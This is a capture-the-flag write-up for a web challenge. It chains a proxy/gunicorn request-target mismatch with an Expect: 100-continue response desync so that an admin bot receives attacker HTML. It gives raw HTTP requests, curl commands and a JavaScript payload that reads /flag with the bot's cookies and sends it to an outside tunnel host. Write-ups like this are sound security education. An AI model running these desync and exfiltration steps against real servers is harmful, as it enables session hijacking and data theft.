# Silk Road

## Summary

two bugs glued together. the proxy and gunicorn disagree on the request target, which opens /preview, and an `Expect: 100-continue` shifts the response queue of the proxy by one, so the bot asks GET /view/<ticket> and receives my /preview response

in the handout you get `app.py`, `bot.py` and the Dockerfiles, nothing else, the Dockerfile does `COPY app/app.py proxy.py /challenge/` but there's no `proxy.py` in the zip

requests go `Client -> proxy.py (h11) -> gunicorn 26.2.0 (sync worker) -> Flask`

/flag wants the `admin_session` cookie and only the bot has it, so what i need is js running in the bot on the app origin

## Code analysis

/view/<ticket> runs the title and the content through html.escape, the only xss sink left is `/preview`, it sends the request body back as raw html

```py
@app.post("/preview")
def internal_preview():
    html = request.get_data()

    return Response(
        html,
        status=200,
        content_type="text/html; charset=utf-8"
    )
```

on its side the bot only opens `PUBLIC_URL/view/<ticket>` and kills any navigation that doesn't start with `PUBLIC_URL/view/`. a fetch or an img is not a navigation though, and the bot has egress, so once i have js the exfil is free

```py
if nav_request.is_navigation_request():
    allowed_prefix = (
        PUBLIC_URL + "/view/"
    )

    if not nav_request.url.startswith(
        allowed_prefix
    ):
        route.abort()
        return
```

the proxy blocks /preview. no source for it, so everything i say about it comes from poking the instance: it decodes the %, merges the //, parses `http://` and `https://` before it compares, but what goes to gunicorn is the raw target

gunicorn doesn't care about the scheme, any target with `://` is absolute-form for it and goes in urlsplit (gunicorn/http/message.py:912-919)

```py
if (self.method != "CONNECT"
        and self.uri != "*"
        and not self.uri.startswith("/")
        and "://" not in self.uri):
    raise InvalidRequestLine(bytes_to_str(line_bytes))

try:
    parts = split_request_uri(self.uri)
```

`foo://x/preview` is /preview for gunicorn, and for the proxy it's something else

second piece, when the request has `Expect: 100-continue` gunicorn writes the interim response before it reads the body (gunicorn/http/wsgi.py:207-208)

```py
if req._expected_100_continue:
    sock.send(b"HTTP/1.1 100 Continue\r\n\r\n")
```

the proxy thinks this 100 is the final response and gives a 400 to the client, and the real 200 waits in the queue for whatever request goes upstream next, even from another connection

## Exploitation

no browser will send `foo://x/preview` as request target or let you set Expect, so the requests below are raw ones for a repeater (Burp or ZAP)

straight to /preview, 403 from the proxy

```http
POST /preview HTTP/1.1
Host: silkroad-0a655741a3b3d33c.challsa.nitectf.com
Content-Type: text/html
Content-Length: 11

<b>miau</b>
```

```http
HTTP/1.1 403 Forbidden
content-type: text/plain
content-length: 25
connection: close

Internal endpoint blocked
```

the browser gets the same, refused before it reaches gunicorn

![preview blocked](img/silkroad/screen1.png)

now `foo://x/preview` as target with the same body, and this time gunicorn answers

```http
POST foo://x/preview HTTP/1.1
Host: silkroad-0a655741a3b3d33c.challsa.nitectf.com
Content-Type: text/html
Content-Length: 11

<b>miau</b>
```

```http
HTTP/1.1 200 OK
server: gunicorn
date: Fri, 11 Dec 2026 16:05:38 GMT
content-type: text/html; charset=utf-8
content-length: 11
connection: close

<b>miau</b>
```

with `Expect: 100-continue` on top, the proxy says 400

```http
POST foo://x/preview HTTP/1.1
Host: silkroad-0a655741a3b3d33c.challsa.nitectf.com
Content-Type: text/html
Expect: 100-continue
Content-Length: 11

<b>miau</b>
```

```http
HTTP/1.1 400 Bad Request
content-type: text/plain
content-length: 20
connection: close

Invalid HTTP request
```

where did my 200 go? i sent a plain GET /health after, normally it's this json

![health](img/silkroad/screen2.png)

and the one right after the desync came back with `<b>miau</b>` in text/html in place of the json

```http
HTTP/1.1 200 OK
server: gunicorn
date: Fri, 11 Dec 2026 16:05:42 GMT
content-type: text/html; charset=utf-8
content-length: 11
connection: close

<b>miau</b>
```

from there the plan is short. create a document, start the review, fire the desync right away, before the bot's GET /view/<ticket>. if nobody opened the ticket the proxy has nothing in cache for it, the GET goes upstream and picks up my page, on the app origin, in a browser with the admin cookie

my page does `fetch('/flag')` and throws the result at a listener behind a cloudflared tunnel, by three ways (image, beacon, fetch)

```html
<!doctype html><html><body><script>
(async () => {
  const B = "https://bathroom-browser-cameras-stud.trycloudflare.com";
  let t = "";
  try { t = await (await fetch("/flag", { credentials: "include" })).text(); } catch (e) { t = "ERR " + e; }
  const q = encodeURIComponent(t);
  new Image().src = B + "/i?f=" + q;
  try { navigator.sendBeacon(B + "/b", t); } catch (e) {}
  try { fetch(B + "/p?f=" + q, { method: "POST", mode: "no-cors", body: t }); } catch (e) {}
})();
</script></body></html>
```

## Steps to reproduce

1. create a document with the "Create Document" form of the home page (it only sends `{"title":...,"content":...}` to /upload), mine got `5a3f2e22e53770ac`. hover "View document" to see the id but don't click, its /view page would go in the cache

![create document](img/silkroad/screen3.png)

2. start the review then the desync, fast, the bot does its GET around one second later and in that time i couldn't click and send from the repeater, so terminal for this part. `--expect100-timeout` is important, by default curl waits 1 s for the 100 before it sends the body and the bot is gone by then

```bash
~ ❯ curl -s --noproxy '*' -w ' [%{time_total}s]\n' -X POST https://silkroad-74b10ebf0b5f8282.challsa.nitectf.com/audit/5a3f2e22e53770ac
{"status":"review_started","ticket":"5a3f2e22e53770ac"}
 [0.657235s]
~ ❯ curl -s -o /dev/null --noproxy '*' -w 'desync %{http_code} [%{time_total}s]\n' --expect100-timeout 0.001 -X POST --request-target 'foo://x/preview' -H 'Content-Type: text/html' -H 'Expect: 100-continue' --data-binary @exfil.html https://silkroad-74b10ebf0b5f8282.challsa.nitectf.com
desync 400 [0.575587s]
```

3. one second after, the flag hits the listener, sent by the headless chrome of the bot

```text
2026-12-11T23:00:45.881472 POST /b UA=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/156.0.8078.4 Safari/537.36 BODY=...
2026-12-11T23:00:45.882579 GET /i?f=... UA=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/156.0.8078.4 Safari/537.36 BODY=
2026-12-11T23:00:45.887763 POST /p?f=... UA=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/156.0.8078.4 Safari/537.36 BODY=...
```

same on the listener page

![listener](img/silkroad/screen4.png)
